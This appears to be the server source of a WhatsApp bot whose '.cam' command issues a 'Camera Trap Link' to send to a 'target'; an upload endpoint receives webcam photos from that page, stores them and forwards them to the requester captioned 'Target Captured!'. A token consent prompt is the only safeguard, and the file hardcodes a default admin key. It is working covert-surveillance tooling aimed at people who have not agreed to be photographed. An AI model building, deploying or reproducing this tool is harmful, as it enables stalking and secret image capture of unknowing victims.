'use strict';

const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  DisconnectReason,
  Browsers,
  makeCacheableSignalKeyStore,
  PHONENUMBER_MCC,
} = require('@whiskeysockets/baileys');

const express = require('express');
const pino    = require('pino');
const path    = require('path');
const fs      = require('fs');
const crypto  = require('crypto');

const config = require('./config.json');
const redis  = require('./redis');

// ─── Constants ────────────────────────────────────────────────────────────────

const PORT      = process.env.PORT      || 3000;
const BASE_URL  = process.env.SERVER_URL || config.serverUrl;
const OWNER_JID = `${config.ownerNumber}@s.whatsapp.net`; // pre-built once

const ACCEPTED_FILE = path.join(__dirname, 'accepted_users.json');
const CAPTURES_DIR  = path.join(__dirname, 'captures');

// ─── Startup: ensure dirs + warm cache ───────────────────────────────────────

fs.mkdirSync(CAPTURES_DIR, { recursive: true });

// Track which session dirs already exist — avoids mkdirSync on every upload
const knownSessionDirs = new Set();

// ─── In-memory accepted users (zero disk reads per message) ──────────────────

let acceptedCache = {};
try {
  if (fs.existsSync(ACCEPTED_FILE))
    acceptedCache = JSON.parse(fs.readFileSync(ACCEPTED_FILE, 'utf8'));
} catch { acceptedCache = {}; }

function isAccepted(jid)       { return !!acceptedCache[jid]; }
function setAccepted(jid)      {
  acceptedCache[jid] = true;
  fs.writeFile(ACCEPTED_FILE, JSON.stringify(acceptedCache, null, 2), () => {});
}

// ─── Message store for getMessage (fixes decrypt stalls on retries) ───────────

const msgStore = new Map(); // key → message  (bounded below)

function storeMsg(msg) {
  if (!msg?.key?.id) return;
  msgStore.set(msg.key.id, msg.message);
  // Keep map bounded — drop oldest when over 500
  if (msgStore.size > 500) {
    const firstKey = msgStore.keys().next().value;
    msgStore.delete(firstKey);
  }
}

async function getMessage(key) {
  return msgStore.get(key.id) || undefined;
}

// ─── Text extraction ──────────────────────────────────────────────────────────

function extractText(msg) {
  const m = msg.message;
  if (!m) return '';
  return (
    m.conversation ||
    m.extendedTextMessage?.text ||
    m.ephemeralMessage?.message?.conversation ||
    m.ephemeralMessage?.message?.extendedTextMessage?.text ||
    m.buttonsResponseMessage?.selectedButtonId ||
    m.templateButtonReplyMessage?.selectedId ||
    m.interactiveResponseMessage?.nativeFlowResponseMessage?.paramsJson ||
    ''
  );
}

function getSender(msg) {
  return msg.key.participant || msg.key.remoteJid;
}

// ─── Socket ref ───────────────────────────────────────────────────────────────

let sock = null;

// Typing helper — sends "typing…" then clears after reply
async function withTyping(jid, fn) {
  try { await sock.sendPresenceUpdate('composing', jid); } catch {}
  try {
    await fn();
  } finally {
    try { await sock.sendPresenceUpdate('paused', jid); } catch {}
  }
}

// ─── Express ──────────────────────────────────────────────────────────────────

const app = express();
app.use(express.json({ limit: '20mb' }));
app.use(express.static(path.join(__dirname, 'public')));

app.get('/admin',      (_req, res) => res.sendFile(path.join(__dirname, 'public', 'admin.html')));
app.get('/track/:id',  (_req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));

// ── Pairing code ──────────────────────────────────────────────────────────────
app.post('/api/pair', async (req, res) => {
  const { phone, key } = req.body;
  const validKey = process.env.ADMIN_KEY || config.adminKey || 'ABDUL111';

  if (!key || key !== validKey)
    return res.status(401).json({ error: 'Invalid admin key. Access denied.' });
  if (!phone)
    return res.status(400).json({ error: 'Phone number required' });
  if (!sock?.authState?.creds)
    return res.status(503).json({ error: 'Bot not ready — wait a moment and retry' });

  try {
    const cleaned    = phone.replace(/\D/g, '');
    const customCode = (process.env.PAIR_CODE || config.pairCode || 'ABDUL111').toUpperCase();
    const code       = await sock.requestPairingCode(cleaned, customCode);
    console.log(`[Pair] ${cleaned} → ${code}`);
    res.json({ code: code.match(/.{1,4}/g)?.join('-') || code });
  } catch (err) {
    console.error('[Pair]', err.message);
    res.status(500).json({ error: err.message });
  }
});

// ── Image upload ──────────────────────────────────────────────────────────────
app.post('/upload/:id', (req, res) => {
  const { id }    = req.params;
  const { image } = req.body;
  if (!image) return res.status(400).json({ error: 'No image data' });

  // Respond immediately and close connection — tracker page doesn't need keep-alive
  res.set('Connection', 'close').json({ ok: 1 });

  // Everything else runs after response is sent
  setImmediate(async () => {
    try {
      const raw       = image.replace(/^data:image\/jpeg;base64,/, '');
      const imgBuffer = Buffer.from(raw, 'base64');

      // Create session dir only once per session ID
      const sessionDir = path.join(CAPTURES_DIR, id);
      if (!knownSessionDirs.has(id)) {
        fs.mkdirSync(sessionDir, { recursive: true });
        knownSessionDirs.add(id);
      }

      // Non-blocking disk save
      fs.writeFile(path.join(sessionDir, `${Date.now()}.jpg`), imgBuffer, () => {});

      // Resolve who requested this session — fall back to hardcoded owner
      const ownerJid = (await redis.getSessionOwner(id)) || OWNER_JID;

      if (sock) {
        await sock.sendMessage(ownerJid, {
          image:    imgBuffer,
          caption:  `📸 Target Captured!\nSession: ${id.slice(0, 8)}…`,
          mimetype: 'image/jpeg',
        });
      }
    } catch (err) {
      console.error('[Upload]', err.message);
    }
  });
});

// ─── WhatsApp Bot ─────────────────────────────────────────────────────────────

let waVersion = null; // cached — never re-fetch on reconnect

async function startBot() {
  const { state, saveCreds } = await useMultiFileAuthState('auth_info');

  if (!waVersion) {
    const { version } = await fetchLatestBaileysVersion();
    waVersion = version;
    console.log(`[WA] Version: ${version.join('.')}`);
  }

  sock = makeWASocket({
    version:  waVersion,
    logger:   pino({ level: 'silent' }),
    auth: {
      creds: state.creds,
      // CacheableSignalKeyStore speeds up signal decryption
      keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'silent' })),
    },
    browser:                     Browsers.macOS('Desktop'),
    printQRInTerminal:           false,
    syncFullHistory:             false,
    markOnlineOnConnect:         false,
    generateHighQualityLinkPreview: false,
    connectTimeoutMs:            20_000,
    keepAliveIntervalMs:         8_000,
    retryRequestDelayMs:         200,
    maxMsgRetryCount:            3,
    getMessage,  // ← critical: prevents decrypt stalls on retry
  });

  sock.ev.on('creds.update', saveCreds);

  let reconnectDelay = 3000;

  sock.ev.on('connection.update', ({ connection, lastDisconnect }) => {
    if (connection === 'close') {
      const code = lastDisconnect?.error?.output?.statusCode;
      console.log(`[WA] Closed — code ${code}`);

      if (code === DisconnectReason.loggedOut) {
        console.log('[WA] Logged out. Delete auth_info and restart.');
        return;
      }

      // Undefined code = not paired yet or network blip — back off to avoid spam
      if (!code) {
        console.log(`[WA] Retrying in ${reconnectDelay / 1000}s…`);
        setTimeout(() => { reconnectDelay = Math.min(reconnectDelay * 2, 30000); startBot(); }, reconnectDelay);
      } else {
        reconnectDelay = 3000; // reset on a real code
        setTimeout(startBot, 1000);
      }
    } else if (connection === 'open') {
      reconnectDelay = 3000;
      console.log(`[WA] ✅ ${config.botName} connected!`);
    }
  });

  sock.ev.on('messages.upsert', ({ messages, type }) => {
    if (type !== 'notify') return;
    for (const msg of messages) {
      if (!msg.message) continue;
      storeMsg(msg);                           // cache for getMessage
      handleMessage(msg).catch(console.error); // fire-and-forget
    }
  });
}

// ─── Command Handler ──────────────────────────────────────────────────────────

async function handleMessage(msg) {
  const receiveTime = Date.now();
  const jid         = msg.key.remoteJid;
  const senderJid   = getSender(msg);
  const text        = extractText(msg).trim();

  if (!text) return;

  // ── Agreement button responses ────────────────────────────────────────────
  if (text === 'agree_cam' || text === 'decline_cam') {
    await withTyping(jid, async () => {
      if (text === 'agree_cam') {
        setAccepted(senderJid);
        await sock.sendMessage(jid,
          { text: '✅ *Agreement Accepted!*\nSend `.cam` again to get your link.' },
          { quoted: msg }
        );
      } else {
        await sock.sendMessage(jid, { text: '❌ Agreement Declined.' }, { quoted: msg });
      }
    });
    return;
  }

  if (!text.startsWith('.')) return;

  const cmd = text.split(' ')[0].toLowerCase();

  // Send typing indicator immediately — user sees response is coming
  await withTyping(jid, async () => {

    switch (cmd) {

      // ── .ping ─────────────────────────────────────────────────────────────
      case '.ping': {
        const ms = Date.now() - receiveTime;
        await sock.sendMessage(jid,
          { text: `Pong! 🏓\nLatency: *${ms}ms*` },
          { quoted: msg }
        );
        break;
      }

      // ── .menu ─────────────────────────────────────────────────────────────
      case '.menu': {
        await sock.sendMessage(jid, {
          text:
`╭━━━━━━━━━━━━━━━━━╮
┃  *${config.botName}*
╰━━━━━━━━━━━━━━━━━╯

📌 *.ping*  — Check latency
📋 *.menu*  — Show commands
📸 *.cam*   — Camera trap link

_Powered by ${config.botName}_`,
        }, { quoted: msg });
        break;
      }

      // ── .cam ──────────────────────────────────────────────────────────────
      case '.cam': {
        if (!isAccepted(senderJid)) {
          // Buttons with plain-text fallback
          try {
            await sock.sendMessage(jid, {
              text:
`*📋 ADMIN AGREEMENT*

By proceeding you confirm:
• You have *full legal authorization* to use this on the target device.
• You will NOT misuse it for unauthorized surveillance.
• You accept *full legal responsibility*.`,
              buttons: [
                { buttonId: 'agree_cam',   buttonText: { displayText: '✅ YES, I Agree' }, type: 1 },
                { buttonId: 'decline_cam', buttonText: { displayText: '❌ NO, Decline'  }, type: 1 },
              ],
              headerType: 1,
            }, { quoted: msg });
          } catch {
            await sock.sendMessage(jid, {
              text:
`*📋 ADMIN AGREEMENT*

By proceeding you confirm:
• You have *full legal authorization* to use this on the target device.
• You will NOT misuse it for unauthorized surveillance.
• You accept *full legal responsibility*.

Reply *agree_cam* to accept or *decline_cam* to decline.`,
            }, { quoted: msg });
          }
        } else {
          // Reuse an existing live session or mint a fresh one
          let uid = await redis.getActiveSession(senderJid);
          if (!uid) {
            uid = crypto.randomBytes(16).toString('hex');
            await redis.saveSession(uid, senderJid);
          }

          const trackUrl = `${BASE_URL}/track/${uid}`;
          await sock.sendMessage(jid, {
            text:
`📸 *Camera Trap Link*

🔗 ${trackUrl}

_Send this to the target. Photos arrive on your WhatsApp._
_Link expires in 24 hours._`,
          }, { quoted: msg });
        }
        break;
      }

      default:
        break;
    }

  }); // end withTyping
}

// ─── Boot ─────────────────────────────────────────────────────────────────────

app.listen(PORT, () => {
  console.log(`[Server] ✅ Port ${PORT}`);
  console.log(`[Server] Admin → ${BASE_URL}/admin`);
  startBot();
});
